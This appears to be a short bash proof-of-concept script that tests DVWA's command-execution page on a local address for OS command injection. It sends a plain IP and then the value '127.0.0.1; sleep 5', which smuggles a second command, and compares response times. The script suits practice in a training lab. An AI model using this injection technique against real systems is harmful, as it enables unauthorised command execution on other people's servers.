#!/usr/bin/env bash
set -euo pipefail
BASE="${BASE:-http://127.0.0.1:8081}"
: "${DVWA_COOKIE:?set DVWA_COOKIE to an authenticated medium-security cookie}"
for ip in '127.0.0.1' '127.0.0.1; sleep 5'; do
  curl -sS -o /dev/null -b "$DVWA_COOKIE" \
    -w "%{time_total}s  ip=$ip\n" \
    "$BASE/vulnerabilities/exec/" \
    --data-urlencode "ip=$ip" --data "Submit=Submit"
done
